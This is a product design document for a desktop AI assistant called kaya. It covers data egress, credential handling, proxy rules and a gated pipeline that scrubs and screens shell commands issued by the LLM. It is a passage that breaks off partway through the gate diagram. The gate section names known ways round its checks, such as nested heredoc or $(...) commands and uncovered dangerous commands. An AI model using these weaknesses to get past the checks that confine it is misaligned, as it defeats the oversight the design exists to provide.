# kaya · Privacy First Design

> **The top priority is user privacy. Never leak private information to the LLM.**
>
> This is the starting point for product decisions — not a "security note" tacked on at
> the end of the document. Before writing the first line of code, every design must answer
> the question: **"Once this data goes out, can it be recalled?"** If not, redact it
> before it leaves.

> **Current status: kaya desktop is currently released for macOS Universal only (the Windows edition has been discontinued); references below to Windows semantics or earlier compatibility work reflect historical engineering design records.**

---

## 1. Desktop Chat permissions

Desktop turns with local AGY status use an isolated temporary thread without shared memory or workspace write tools. Assistant replies and tool results stay out of shared conversation history. After AGY exits, subsequent ordinary turns can continue the original persistent thread.

Local interactive Chat can read and change ordinary files in `~/.kaya/` and the selected authorized project. This includes settings, history, audit records and shared memory. Host controls such as CLI and proxy settings, the model library and Agent hooks remain protected. The selected model may receive tool results and memories. Kaya accounts using the same local data directory share memory. Restricted entry points retain the file and command checks described below.

On Apple silicon, the host stores managed Codex programs, custom Agent definitions and command aliases in `~/.kaya-host/agent-runtimes/codex/`, `~/.kaya-host/agents.d/` and `~/.kaya-host/agent-overrides.json`. Workspace commands cannot access this directory. Granting project access to Codex saves a digest of the project identity and grant in `~/.kaya-host/codex-grants/`. Revocation removes the digest. Restoring the project database alone cannot restore access.

On Apple silicon, Kaya binds each saved API key to its provider and protocol endpoints (`endpoint_v1`) in the system Keychain. After upgrading from a version without bindings, existing unbound keys are reused and backfilled once during the first model-library load, overview, or gateway refresh, sealing a one-time completion watermark; editing endpoints in Settings while the existing binding is still valid re-signs the saved key automatically. Any unbound key left after the watermark is sealed (leftover, dormant, orphan, or downgrade-migrated) or any binding that no longer matches the on-disk endpoints fails closed — verify all endpoints and re-enter the key in the model library to save. Desktop Chat, IM and the CLI share the erasure counter and lock in `~/.kaya-host/codex-memory/`. Restoring workspace files cannot authorize a request from before a clear.

Local commands and their descendants cannot access the network directly. Each remote Git and GitHub read or write requires separate approval. Your approval and Kaya's first check of the target after approval must both finish within 90 seconds of the prompt. Passing that check consumes the approval. The deadline does not apply to subsequent preparation or transfer. Cancellation or a change of turn ownership or target still stops the operation.

An approved push sends the selected commits and required history to the displayed repository as original Git objects. Creating a pull request sends the fields shown in the dialog. The host or system SSH handles credentials. Approvals cannot be reused from history or memory. A network interruption can leave a write unconfirmed.

---

## 2. Data Flow: What Leaves the Machine, What Stays Local

```
Your Mac                                                          LLM endpoint
┌──────────────────────────────────────────────┐                ┌──────────────┐
│                                              │                │              │
│  ┌──────────┐   run_shell (independent subprocess) │                │              │
│  │ Real zsh │ ──────────────────────► [policy]│                │              │
│  │ (user)   │                    │           │                │              │
│  └──────────┘                    │           │                │              │
│        ▲                         ▼           │                │              │
│        │  PTY output             [safety]   │                │              │
│        │  (LLM is an observer)    │           │                │              │
│        │                          ▼           │                │              │
│        │                       [exec]          │                │              │
│        │                          │           │                │              │
│        │                          ▼           │                │              │
│        │                       [scrub]         │                │              │
│        │                          │           │                │              │
│  ┌──────────┐                     │           │   Already-     │              │
│  │ Chat UI  │ ◄──── LLM response ─┘           │   redacted     │              │
│  │ (front   │ ────────────── invoke("llm_chat") ───────────────► │              │
│  │  end)    │                                  │                │              │
│  └──────────┘                                  │                │              │
│      │                                         │                │              │
│      ▼                                         │                │              │
│  localStorage (UI state; reasoning not stored) │                │              │
│  ~/.kaya/                                      │                │              │
│    ├─ conversations/c_*.json (LLM context)     │                │              │
│    ├─ audit/s_*/events-*.jsonl (audit)         │                │              │
│    └─ debug/s_*/turn-N.json (optional, dev-only)│               │              │
└──────────────────────────────────────────────┘                └──────────────┘
```

**Only three things** leave your machine to the LLM endpoint: the scrubbed user
input, the scrubbed tool output, and the scrubbed LLM request body. **The API key
itself** is only sent in the LLM auth header — never in the body. **Prompt
content** is post-scrubbing content, not the raw input.
Additionally: the read-only git digests **collected by kaya itself** for task-queue
perception (perceive / report turns) are likewise truncated and then Strict-scrubbed
before entering the prompt (they do not go through the policy gate; see §7.10 for the
implementation details) — they fall under "the scrubbed LLM request body" and add no
new egress.

**Pasted images (2026-10-02)**: images pasted into Chat (Cmd+V) are re-encoded
through a canvas (all metadata such as EXIF/GPS stripped, downscaled to a 1568px
long edge) and then **leave only toward the model you currently have selected** —
on the BYOK path they route through the local model gateway (§7.11; fail-closed with no direct bypass) to the target provider as rig `image_base64`
multi-part content, transiting no third party; the IM-channel and CLI construction
points are hard-wired empty, so mirroring / remote access never carry images out.
The image bytes travel in the dedicated `ChatArgs.images` field and **never enter
the text guard / scrub pipeline** (base64 image data is indistinguishable in
shape from a high-entropy secret — running the guard on it would mis-redact and
then truncate it; this is structural, see §4.2.1). **The built-in model (the
yunhou `/chat` proxy) has supported multimodal images since 2026-12-16**:
images go through the local gateway with the turn to yunhou `/chat` (same
egress and same authorization as text) and **do leave the machine**. When the
server explicitly declares vision unsupported (`supports_vision=false`) the
entry point blocks the request; when no vision capability is declared, the
local catalog only confirms positively and otherwise warns and allows. Image
bytes likewise do not enter the text guard / scrub pipeline. The per-session
byte budget (`message_estimated_bytes`) counts image bytes, so images cannot
bypass the session cap.

When an image message is sent, the image is also staged with 0o600 permissions
under `~/.kaya/tmp-images/<chatSessionId>/`; its absolute path is written into
that message's image metadata for the "send to agent" handoff. `/new` and
startup clear the directory. It does not enter message persistence or audit and
does not change the egress described above.

When a Codex turn carries images or a handoff summary, Kaya verifies an
ephemeral thread with no rollout path before submitting the user message.
The locked protocol's echoed image item counts toward the 1 MiB inbound
limit. Requests above that limit fail before submission. Text follow-ups can
reuse that thread only while it is live and the session, route, permissions
and erasure generation still match. Its tools stay restricted and it does
not contribute to persistent memory. Kaya does not copy images or handoff
summaries into persistent threads. Persistent threads can retain a rollout
in the isolated CODEX_HOME. For handoffs between providers, Kaya verifies the
authorized scope and erasure generation of each visible source message.
The first model response acknowledges acceptance. The source is consumed
once the continuation commits. A partial failure retains it in memory for
a retry within that scope and generation, and a stop revokes the associated claim.

Egress is fixed and auditable; beyond those three, the only remaining egresses are:

- **Usage-analytics heartbeat** (on by default; can be turned off in Settings →
  Account): while logged in, the app reports
  `{active_seconds, platform, app_version, local_date, occurred_at, client_event_id}`
  to the yunhou server once every 5 minutes. It contains no conversation content,
  no file content, no nickname, no email — no PII of any kind (identity is carried
  by the login JWT); nothing is reported while logged out. It is used for
  operational statistics such as DAU/WAU/MAU and usage duration.
- **Cloud Token usage upload (off by default, explicit opt-in, 2026-10-26)**:
  enabled only after user confirmation in Settings → "Account" → "Cloud Token
  usage", with consent version `kaya-usage-upload-v2`. It uploads only usage
  buckets aggregated by UTC hour or day (source + agent + normalized provider
  key + model id + token counts + request count) and the four device-registration
  fields (random device id, OS family, kaya version, consent version); no
  conversation or tool content is uploaded. See "Cloud Token usage upload" in §8.
- **Remote access (cloud relay; off by default, explicit opt-in, 2026-09-15)**:
  once enabled, desktop conversation content / running-agent status / grant
  approvals are relayed through the yunhou relay server to your browser, and the
  remote side sees exactly what the desktop sees. The relay is in-memory
  pass-through only: it does not parse payloads, does not persist any frame, and
  its access logs contain no payload; all traffic is WSS (TLS). See §4.8. When
  not enabled this egress does not exist; turning off Remote Access (SPA) stops
  browser remote access immediately, while the shared relay remains connected
  solely for cross-device collaboration if `peers.enabled` stays on — it
  disconnects completely only when both are turned off.
- **Update check & one-click update (2026-10-01; official website source 2026-10-04; update channels 2026-11-26)**: "Check for updates" anonymously GETs a version manifest for the user-selected channel (`stable` default, `beta` including RC, or `alpha`) from the kaya website (`/api/kaya/desktop/latest`, `/api/kaya/desktop/beta/latest`, or `/api/kaya/desktop/alpha/latest`; cn → yunhouai.com, intl → yhai.dev). Only the URL path reflects the selected channel — no login state, user content, device identifier, or credentials are sent. On macOS, "Download and install" anonymously GETs `latest.json` from the same channel on the official website (`/downloads/kaya/latest.json`, `/downloads/kaya/beta/latest.json`, or `/downloads/kaya/alpha/latest.json`; cn → www.yunhouai.com, intl → yhai.dev — never falling back to Stable or GitHub), re-validates channel stage admission and expected version, and replaces the local `.app` only after minisign signature verification. Both requests are read-only downloads registered under the `Updates` egress scope and follow the application proxy settings (explicit direct mode when disabled; fail closed when unavailable).
- **BYOK model-usage probe (2026-10-12, settings redesign)**: the entry status
  cards in Settings → "Models" send a read-only GET to the provider's **own**
  usage endpoint, keyed off the entry's base_url (currently covering DeepSeek
  `/user/balance`, Moonshot `/v1/users/me/balance`, SiliconFlow
  `/v1/user/info`, and OpenRouter `/api/v1/credits`). Boundaries: the API key
  travels only in the `Authorization: Bearer` header (read from the keychain
  by Rust, never leaving the Rust process); the HTTP client follows the
  application proxy settings (explicit direct mode when disabled); providers
  whose host is not in the adapter table get **zero egress** (no request is
  made and the card shows "usage query unavailable"); probed amounts are
  only returned to the frontend for display — they never enter the audit
  JSONL, never enter debug dumps, and never enter the LLM context; app_log
  records only `{provider_id, status}` (never the amount; since the
  2026-10-16 provider-hierarchy refactor, probing and logging are both
  provider-scoped). The usage cache is
  session-scoped in-memory (TTL 5min) — never written to disk and never
  persisted via the persist store.
- **OpenCode session-routing header (2026-10-19)**: when an OpenCode
  provider is selected, Chat / CLI requests carry the OpenCode-required
  `x-opencode-session` header (derived from the Kaya conversation id via
  SHA-256, stable across turns of the same conversation, and never containing
  the raw conversation id) plus `User-Agent: kaya`. These headers are injected
  only for OpenCode base URLs; other BYOK providers do not receive them.
  One-shot auxiliary calls without a conversation use a random session value;
  audit and debug dumps never record these headers.
- **Provider catalog (2026-10-16, provider-hierarchy refactor): a build-time
  snapshot with zero runtime egress**. The "Add provider" picker in
  Settings → "Models" is fed from
  `crates/kaya-core/data/provider_catalog.json` (a distilled snapshot of
  models.dev, refreshed offline by `scripts/fetch-provider-catalog.mjs` and
  committed to git) plus a hand-maintained local overlay
  (`provider_catalog_overlay.toml`); both are **embedded at compile time**
  (`include_str!`, merged in memory via OnceLock; the
  `provider_catalog_list` command is a pure in-memory read) — **the app
  never contacts models.dev or any static provider-catalog source at runtime**; the catalog
  carries only public endpoint URLs and model-id lists, no credentials.
- **Model-list discovery (`/models`)**: **Find online models** on a saved provider sends a read-only GET to its configured endpoint (probe order: Chat, OpenAI, Anthropic; Anthropic uses `{base}/v1/models`, Chat/OpenAI `{base}/models`). Opening, saving, signing in and restarting do not trigger provider online discovery. Embedded static provider/capability catalog lookups and the ChatGPT subscription catalog require no network. By contrast, the built-in Yunhou authorized model catalog (`GET /chat/models`) is a separate authenticated read-only catalog request triggered only with active paid/trial entitlement (for example on startup when a built-in model is active, when opening the model switcher, attaching pending images on a built-in model, after a paid entitlement refresh succeeds, or when refreshing after an upstream model rejection); it carries only the auth header and never includes conversation text or pending image bytes. Built-in catalog parsing, model switching, persisted selection rehydration, and `builtin:<model>` route/gateway snapshot installation enforce isomorphic Rust/TypeScript model-ID admission checks (trimmed 1..=128 restricted ASCII characters `[A-Za-z0-9._:/@-]` starting with an ASCII alphanumeric character, no control characters, `..`, `//`, URL schemes, or query strings, combined with Balanced credential-pattern detection and delimiter-boundary scanning to reject top-level or embedded known vendor credential prefixes, JWTs, and URL-safe high-entropy opaque long tokens containing `_` or `-` without echoing rejected values; credential-shaped display names fall back to the validated model ID and credential-shaped provider labels are cleared) so malformed identifiers cannot enter the WebView, `localStorage`, gateway request events, or usage records.
  - **Auth and boundaries**: an API key goes only into the
    `Authorization: Bearer` (chat/openai; omitted for local endpoints such
    as Ollama that have no key) or `x-api-key` + `anthropic-version`
    (api_key + anthropic) auth header; **OAuth access tokens use
    `Authorization: Bearer` for every protocol**. Rust reads credentials from
    the keychain and they never leave the Rust process. The HTTP client follows
    the application proxy settings (explicit direct mode when disabled);
    **redirects are disabled** (3xx is not
    followed, so the key is never carried to the Location host); the overall
    timeout is **10 seconds**; the response body is **read with a bounded
    stream, capped at 2 MiB** (the read aborts immediately past the cap
    instead of waiting for the full body) and is parsed as `{data:[…]}`,
    **extracting only the validated model ids** (trimmed, non-empty,
    ≤200 chars, no control characters) — the rest of the body never enters
    the library, logs, or LLM context. Since 2026-10-22 the body is **no
    longer scrubbed before parsing** (the high-entropy fallback used to
    rewrite dated model ids such as `claude-sonnet-4-20250514` into
    `[REDACTED:entropy-string]` and persist that; the privacy boundary is
    kept by "ids only, zero logs, zero context" instead). Phase 3 OAuth
    providers resolve the access token
    through `resolve_bearer` (the token only goes to that provider's own
    base_url); not signed in or already marked expired **fails closed before
    any request is sent** (zero network); a transient refresh failure retries
    with the old token (bounded by the upstream 401). Anthropic without a
    local key fails closed the same way; 401/403 and other non-2xx statuses
    **never read the body** and only produce a fixed error code.
  - **Results and logs**: the current editor gets validated candidate IDs, a timestamp and a fixed status. Before returning results, Rust rechecks the provider's edit revision and a digest of the credential used; stale results are discarded. No discovery result changes the library, backup, bindings or routes. API keys, response bodies, candidate lists and credential digests stay out of app logs, audit, debug exports and LLM context. Rejecting secret-shaped IDs logs only the provider ID and count. Only an explicit save uses the library transaction; conflicting revisions cannot write. Removal records are saved with that provider's models and contain no credentials.
- **Provider OAuth device authorization (2026-10-17, Phase 3; Kimi is
  implemented with real-device verification still pending)**: clicking
  "Sign in" on a provider's detail page in Settings → "Models" starts a
  device-code flow (RFC 8628) against the **official Kimi authorization
  service `https://auth.kimi.com`**: `POST
  /api/oauth/device_authorization` returns a user_code and a verification
  URL, then `POST /api/oauth/token` is polled at the server-provided
  interval until approved / denied / expired; near expiry or after an
  upstream 401 the refresh_token is rotated at the same endpoint. The
  verification URL shown in the UI uses the official reference value
  `https://www.kimi.com/code/authorize_device` (**the real-device response
  is authoritative**); it is opened in the **system browser** for the user
  to approve. The credential data surface has exactly three parts:
  - **(a) Identity metadata**: only the public client_id plus the four
    `X-Msh-*` headers (`Platform: kimi_cli`, the kaya package version, the
    fixed device name `kaya-desktop`, and a per-provider random UUID device
    id); **no hostname, no device model / OS-version fingerprint**.
  - **(b) Protocol parameters**: poll requests carry the device_code and
    refresh requests carry the refresh_token; both also carry grant_type /
    client_id, sent as form parameters to `auth.kimi.com` over TLS —
    **never to any other party**. HTTP follows the application proxy settings
    (explicit direct mode when disabled) and has **disabled redirects** (so
    the parameters can never follow a Location to a
    third-party host), a 10-second per-request timeout, a bounded response
    read (64 KiB), and a 15-minute polling deadline (interval clamped to
    1–30 s, `slow_down` adds 5 s).
  - **(c) Token material**: access / refresh tokens live only in the
    system keychain and Rust process memory (§8) and are **never exposed to
    the frontend / IPC / logs / the audit trail / debug dumps**; the UI
    only receives the user_code, the verification URL, and fixed error
    sentinels (`oauth_poll_*` / `oauth_begin_failed` /
    `oauth_token_persist_failed` etc., zero upstream body echo).
  In the shipped catalog **Kimi Coding Plan declares a startable OAuth**
  (device flow, with a sign-in entry in the UI); **Anthropic still
  declares API Key only** (the oauth block is a coming placeholder, and its
  OAuth entry is not rendered). `provider_oauth_start` fails closed on the
  Rust side for unopened / unstartable entries (zero network).
- **Provider OAuth browser authorization (2026-10-27; OpenAI ChatGPT
  subscription / Codex is implemented, real-account acceptance still
  pending)**: for the **OpenAI ChatGPT subscription (Codex)** catalog entry,
  the sign-in button in Settings → Models uses the browser Authorization Code
  + PKCE flow. It is a **separate flow** from the Kimi device flow above
  (dispatched by the catalog-declared flow; neither affects the other):
  - **(a) Authorization surface**: `oauth/authorize` against the **Codex
    official authorization service `https://auth.openai.com`** (public
    client `app_EMoamEEZ73f0CkXaXp7hrann`; scope `openid profile email
    offline_access api.connectors.read api.connectors.invoke`; extra
    parameters `id_token_add_organizations=true` /
    `codex_cli_simplified_flow=true` / `originator=codex_cli_rs`). The user
    approves in the **system browser**; the authorization code returns to a
    **loopback listener bound to `127.0.0.1`** (only the officially
    registered ports 1455 → 1457). PKCE uses S256; `state` is random and
    **compared verbatim** (a mismatch means zero token exchange); the
    callback waits at most 15 minutes. The wait is a **loop**: only
    `GET /auth/callback` is accepted — any other path (favicon / port
    probe / wrong path) gets a fixed 404 and the listener **keeps
    waiting** (a stray request must not steal the real callback); the
    **`state` is validated first**, so neither a denial nor a missing code
    can bypass the state gate. **Mismatches are tolerated in a bounded
    way** (2026-10-28): the loopback port is open to any local process, so
    "one mismatch terminates the sign-in" would hand every local program a
    one-shot kill switch for the login in progress; a few mismatches
    (`state` mismatch / stale-session callback / local probe) only get the
    fixed failure page and the listener keeps waiting — it fails closed
    only after consecutive mismatches reach the bound (5). The response
    page is the **200 success page only when the `state` passed and a code
    was obtained**; a mismatch / denial / missing code always gets the
    fixed failure page with a **non-200** status and zero echo (`state` /
    `code` / `error_description` never appear in the page).
  - **(b) Token-exchange surface**: the code is POSTed as a form
    (`grant_type=authorization_code` / `code` / `redirect_uri` /
    `client_id` / `code_verifier`) to `https://auth.openai.com/oauth/token`;
    refresh uses the same endpoint but with a **JSON body**
    (`Content-Type: application/json`, key set `grant_type=refresh_token` /
    `client_id` / `refresh_token`, **without scope** — matching the Codex
    official client).
    HTTP uses the application proxy (explicit direct mode when disabled), **redirects disabled**, 10 s
    per-request timeout, bounded response reads (64 KiB).
  - **(c) Credential surface**: access / refresh tokens and optional `account_id`
    are persisted together in the system keychain and used in Rust memory. The **ID token
    is parsed only in memory for `chatgpt_account_id` and `exp` and then discarded**;
    it never reaches disk / IPC / logs / audit / debug dumps. The
    authorization code / PKCE verifier / ID token are **structurally absent
    from IPC**. `state` and `code_challenge` appear **only in the authorization
    URL query** shown to the user and opened in the system browser; they have
    no separate wire fields and never reach logs / audit / Debug (Debug uses
    `debug_safe_url` to strip the query). The callback query is not logged and
    does not reflect `error_description` (a fixed HTML page is returned).
  - **(d) Upstream isolation**: the ChatGPT subscription upstream is
    **`https://chatgpt.com/backend-api/codex/responses`** (the Codex
    official contract), **not** `api.openai.com` — a subscription token and
    an API key belong to two different products and are never exchanged. In
    the catalog, `openai-chatgpt` (OAuth only) and `openai` (API Key only,
    `https://api.openai.com/v1`) **coexist**; the endpoint allowlist keeps
    failing closed at sign-in, persistence and resolution (subscription
    tokens only ever go to chatgpt.com).
  - **(e) Account identity header**: the ChatGPT upstream additionally
    requires a `chatgpt-account-id` header (parsed from the ID token's
    `https://api.openai.com/auth` claims). It is persisted with the token bundle in the system keychain and used in **Rust
    memory** as an upstream identity header — **never in IPC / logs / audit
    / debug dumps**; inbound forgeries of the same header are stripped
    (reserved-header table) and model-library custom headers may not set it
    (no account mixing). A missing account id means the route is treated as
    having **no usable credential** (fail closed): the shell assembles no
    credential for it and the gateway **hard-rejects** such a request with
    401 and **zero upstream traffic** (a fixed, content-free error body);
    an empty identity header is never sent upstream.
  - **(f) Model list**: the ChatGPT backend has **no** `/models` directory
    contract this design can rely on — **no path guessing** (online
    discovery is refused for this entry with **zero network**); the model
    list comes from the **compile-time static catalog** (embedded metadata
    for the OpenAI coding models).
  In the shipped catalog **OpenAI ChatGPT subscription (Codex) declares a
  startable OAuth** (browser flow, with a sign-in entry in the UI; an
  oauth-only entry instantiates as OAuth by default and its auth-kind
  selector does not render the API Key option). **The OpenAI API Key entry
  and Anthropic still declare API Key only**.

**All state stays on the local machine**: UI state lives in `localStorage`; LLM
context / audit / debug live under `~/.kaya/`. Local state is not automatically
synced to the cloud; the usage-analytics heartbeat (see above) is on by default,
can be turned off in Settings, and carries only application alive duration /
platform / version number. Cloud Token usage upload is a separate opt-in channel
that requires explicit consent.

**Default model source's data egress (round-138, 2026-08-04; the old client-side trimming was removed)**: by default kaya
uses the **built-in model** (the yunhou `/chat` proxy) — scrubbed chat content
is sent over your login token (JWT) to the **yunhou first-party server**, which
answers with yunhou's DeepSeek key. The old client trimmed to the server's
limits before sending (message count / per-message bytes / total bytes — the
oldest history was dropped first). That client-side hard limit is removed:
message history, system content and the tool list are now sent in full, with
only protocol-shape repairs such as tool_call / tool-result pairing remaining.
The server can still enforce its own context and request limits and reject an
oversized request. The login token (refresh_token) lives only in
macOS Keychain. Switching to **Ollama** (local inference) keeps inference and conversation / tool content on the machine; the signed-in usage heartbeat and explicitly consented cloud Token usage upload are separate channels, independent of the provider choice.
Switching to **OpenAI compatible** sends content to your chosen provider. Local
state storage still has no central server — but the default data **egress**
goes through the yunhou server, a change since round-138 that the privacy
positioning must state explicitly.

**Application proxy (2026-10-30; scoped and per-protocol routing added
2026-11-02): the network-intermediary boundary**. Once the manual proxy is
enabled in Settings → General → Network Proxy, kaya's **own** outbound requests
(built-in Chat / BYOK / OpenAI Responses / audit judge / OAuth / model discovery
and connectivity checks / Tavily / usage reporting / website update manifest and
updater downloads / Feishu, Slack, WeCom and Remote REST and WSS / remote gateway
upstreams) connect to **the proxy server you selected** by default. Its operator
may see destination hosts, timing and metadata visible outside TLS. This is a
user-selected network intermediary: kaya's five gates do not change that fact and
do not endorse the proxy. The boundaries are:

- **Shell is untouched**: application settings never write `HTTP_PROXY` /
  `HTTPS_PROXY` / `ALL_PROXY` / `NO_PROXY` (or case variants), shell profiles,
  `CommandBuilder.env`, PTY launch arguments or the `run_shell` environment
  snapshot. Terminal commands, manually started processes, LLM `run_shell`
  children and coding agents launched in the terminal are unaffected. To proxy
  those commands, users must export proxy variables themselves (the settings UI
  says so explicitly). A `run_shell` child only ever sees proxy variables from
  the user's own Shell snapshot.
- **Loopback is always direct**: `localhost` and its subdomains, `127.0.0.0/8`
  and `::1` are built-in, non-removable bypass rules. The local gateway listener,
  OAuth loopback listener and health checks never use the proxy.
- **Bypass validation before saving**: entries must be hostnames (optionally
  prefixed with a dot), valid IPv4 / IPv6 addresses (IPv6 may be bracketed), or
  valid CIDRs. URLs, user info, ports, paths, wildcards, blank entries and
  malformed networks are rejected. reqwest 0.12 / 0.13 and WebSocket share this
  validation; invalid configurations cannot enter the proxy runtime.
- **Legacy bypass compatibility on load**: older versions may already have
  written URLs, ports, paths, underscores or non-ASCII entries into
  `proxy.json`. The runtime load ignores those entries one by one and keeps the
  valid ones; an invalid entry is never interpreted as a broader direct
  exception (the affected target returns to the proxy path, which is the safe
  direction), and no export other than the explicitly direct scopes becomes
  unavailable because of one legacy entry. Loading never rewrites the user's
  on-disk configuration, and saving new configurations still rejects invalid
  entries strictly. Diagnostics record only the **number** of ignored entries —
  never a raw internal host name. That count is surfaced through the existing
  proxy configuration snapshot (`legacy_bypass_ignored`) and shown in Settings as a
  content-free notice ("Ignored N unrecognized direct-connection exception(s); they
  now go through the proxy."); the raw entries / host names never enter the DTO,
  IPC, logs or UI. An explicit user save rewrites the file with the filtered
  list, and the count returns to zero.
- **Bypass domain matching**: a domain entry matches itself and its subdomains;
  one terminal root dot is equivalent on both the configured domain and the target
  host. reqwest 0.12 / 0.13 match both dotted and undotted domain forms, consistent
  with WebSocket bypass. IP/CIDR entries gain no dotted variants; unmatched domains
  still use the configured proxy.
- **Passwords stay in the OS keychain**: proxy passwords are write-only and live
  in four independent internal shared slots: `proxy_password`,
  `proxy_http_password`, `proxy_https_password` and `proxy_socks5_password`.
  Generic secret IPC refuses to read or write them. They never enter
  localStorage, `proxy.json`, app_log, audit or IPC replies. Settings snapshots
  expose only presence metadata: `has_password` for the single endpoint and three
  booleans in `advanced_has_password` for advanced mode. Advanced endpoint
  credentials are never shared or returned to the UI; like `proxy.json`, their
  slots are shared across app variants.
- **Per-protocol endpoints**: the default remains a single proxy endpoint.
  Advanced mode can simultaneously save independently enabled HTTP, HTTPS and
  SOCKS5 endpoints, each with its own authentication. Each target prefers its
  dedicated endpoint, then SOCKS5, and finally the other endpoint type (HTTP over
  CONNECT can carry HTTPS, and an HTTPS proxy can forward HTTP). When the proxy
  is enabled, advanced mode requires at least one enabled endpoint; saving and
  startup reject an empty selection. These are deterministic selection rules, not
  runtime failover: a
  missing selected endpoint or a connection failure never triggers direct access
  or another route.
- **Application proxy scopes**: models, gateway, accounts, usage (Token usage
  upload, heartbeat and their own token refreshes), search, IM channels, remote
  access and updates can independently select proxy or explicit direct access.
  `direct_scopes` records only scopes the user explicitly made direct; old
  configurations default to an empty list, so every scope uses the proxy. Token
  refreshes initiated by a business follow that business's scope (models, remote
  ticket acquisition or usage); account settings and background account refreshes
  follow accounts. A proxied scope never silently becomes direct after a proxy
  failure. Explicitly direct scopes do not read the system proxy, PAC or process
  environment. Confirmed direct scopes remain available despite proxy credential
  failure only when configuration passes semantic validation and the second
  startup snapshot is unchanged. Unparseable configuration, uncertain save
  completion or a changed startup snapshot makes the exceptions unverifiable and
  fails all scopes closed.
- **Failure never falls back to direct (fail closed)**: for scopes selected to
  use the proxy, corrupt configuration, keychain read failure with authentication
  enabled, or startup read timeout marks the runtime unavailable and returns a
  fixed redacted error (`proxy unavailable: check proxy settings in the app`). It
  never silently switches to direct. Proxy connection failures return network
  errors without a direct retry. Only explicitly direct scopes with validated
  configuration and an unchanged second startup snapshot are insulated from proxy
  credential failure. When the proxy is disabled, kaya uses explicit direct mode
  and does not read the system proxy, PAC or process environment. Retaining an
  authentication draft does not trigger a startup keychain read.
- **Credential transaction and control plane**: `proxy.json` contains only
  non-sensitive configuration. Before a password change, `proxy.pending.json` is
  atomically persisted with a random revision and a pending marker (no
  credentials); it is cleared only after configuration commit or password
  confirmation rollback. After interruption or a failed rollback, enabling
  authentication rejects the existing password and requires explicit re-entry;
  disabling the proxy can retain the uncertain marker and remain direct.
  `proxy.json`, `proxy.pending.json`, `proxy.lock` and dotted temporary/backup
  variants are all denied by the Rust/TS control-plane write policy, including
  trusted downloads and redirects. Snapshot `revision` covers only public
  configuration and the transaction marker, never a password or secret hash.
  Authentication Keep checks `expected_revision` under the file lock before
  reading a password; stale or missing provenance is rejected and requires reload
  or an explicit new password. A matching source may edit the endpoint while
  retaining an empty password. Stale-source disable or unauthenticated Keep
  persists and retains pending so a later enable cannot bind another instance's
  password. When uncertain provenance is repaired by an explicit password change,
  saving clears every other Keep slot, including slots for the other mode, before
  clearing pending. This makes the next startup recoverable without allowing a
  later endpoint enable to reuse an unconfirmed password. Any password rollback
  failure retains pending. If final marker completion is uncertain, even after a
  rename has taken effect, the process becomes unavailable. `needs_apply` is
  computed from the source version carried by the Ready snapshot; another
  instance's commit or a same-config password change is shown as pending. A
  successful save returns the new version directly, and a failed save never
  claims the draft was applied.
- **Startup and settings availability**: startup proxy reads are capped at 5s;
  metadata and pre-save old-password reads at 2s. OS reads are single-flight;
  timed-out reads do not spawn duplicate threads and startup waits do not hold
  proxy or save locks, so the user can still disable the proxy. Late results have
  no publication rights; successful reads must still match configuration, random
  revision and runtime generation. OS keychain writes remain subject to system
  authorization and are not claimed to be forcibly cancellable.
- **New requests take effect immediately**: subsequent tool-loop requests, 401
  refresh replays, retries after 429 and updater download after check select the
  current proxy before each actual send; an already-issued HTTP/SSE response may
  finish on its existing connection. Client caches read the generation under the
  same lock used to check, build, backfill and return clients, including gateway
  upstreams, cloud upload, Slack, OpenAI and Feishu. Long-lived OpenAI-compatible
  providers refresh transport per `stream_chat` while retaining session headers.
  Slack reselects after network / 429 waits and connection negotiation. Feishu
  reselects after token/cache waits, before message create/PATCH and between
  self-check stages while retaining caches and TTLs. Message creation is a narrow
  REST operation and does not enter the SDK's implicit store app_ticket request;
  10012 is treated as a business failure.
- **No TLS downgrade**: there is no "ignore certificate errors" switch.
  WebSocket and reqwest 0.12 use embedded webpki-roots; reqwest 0.13 uses
  rustls-platform-verifier. No extra CA setting is provided. Installing an
  enterprise MITM/self-signed proxy CA only in the OS trust store does not make
  WebSocket / reqwest 0.12 trust it; those connections still reject untrusted
  certificates.
- **Redacted errors**: error text contains only protocol, host, port and failure
  category — never passwords, complete authenticated URLs or
  `Proxy-Authorization`. Proxy configuration, passwords and failures are not
  written to app_log, audit or debug capture (the proxy layer has no log egress).
- **Gateway**: only the **remote upstream** uses the proxy; the local gateway
  entrance and `/health` have no outbound request.

Proxy control-plane deny rules are maintained as mirrored Rust policy and TS
replay rules. macOS/Windows comparisons ignore case; Linux remains case-sensitive.
Application proxy settings do not change safety/scrub rules or deny prefixes.

---

## 3. The 5 Gates: scrub is the safety net; policy + safety are the primary defense

The following checks apply to restricted tools. Regular desktop Chat has the workspace access described in §1. Its tool output can include file contents. Pattern-based redaction can miss sensitive data.

```
   User input (what you type / paste)
       │
       ▼
   ┌──────────────────────────────────────────┐
   │  Gate 0 · User input guard               │
   │  Location: front-end runAgent entry      │
   │             + Rust llm_chat entry        │
   │  Action: scrub-first → truncate 32 KiB   │
   │  Failure mode: scrub regex false negative│
   │  Fallback: "Redacted" badge prompt       │
   └──────────────────────────────────────────┘
       │
       ▼  (scrubbed text is already redacted)
   ┌──────────────────────────────────────────┐
   │  Gate 1 · Policy gate (capability policy)│
   │  Location: Rust run_shell stage 1        │
   │  Action: blacklist/whitelist +           │
   │         pipeline segmentation + trusted  │
   │         read (cat ~/.kaya/*              │
   │         / head / tail / grep /           │
   │         sed -n etc.) + trusted download  │
   │         (curl -o ~/.kaya/                │
   │         <safe extension> URL)            │
   │         + redirect gating (> / >> only   │
   │         when the target is under         │
   │         ~/.kaya/ with a safe extension,  │
   │         round-68)                        │
   │  Failure mode: newly added "dangerous    │
   │         command" not covered             │
   │  Fallback: default-deny, LLM receives    │
   │         structured error                 │
   └──────────────────────────────────────────┘
       │
       ▼
   ┌──────────────────────────────────────────┐
   │  Gate 2 · Safety gate (dangerous-command │
   │         detection)                       │
   │  Location: Rust run_shell stage 2        │
   │  Action: DANGEROUS/REPL/OPERATION regex  │
   │  Failure mode: heredoc / $(...) / `...`  │
   │         nesting                          │
   │  Fallback: recursive scan depth=3 + base │
   │         regex                            │
   └──────────────────────────────────────────┘
       │
       ▼  (commands that pass)
   ┌──────────────────────────────────────────┐
   │  Gate 3 · Execute isolation              │
   │  Location: Rust run_shell stage 3        │
   │  Action: zsh -f -c <cmd> (no .zshrc)     │
   │  Design: fully independent of user PTY   │
   │  Limits: 8s default timeout (user-     │
   │         configurable; 30s floor for    │
   │         slow scans like du/find/grep)  │
   │         + 100KB output cap             │
   └──────────────────────────────────────────┘
       │
       ▼  (execution output)
   ┌──────────────────────────────────────────┐
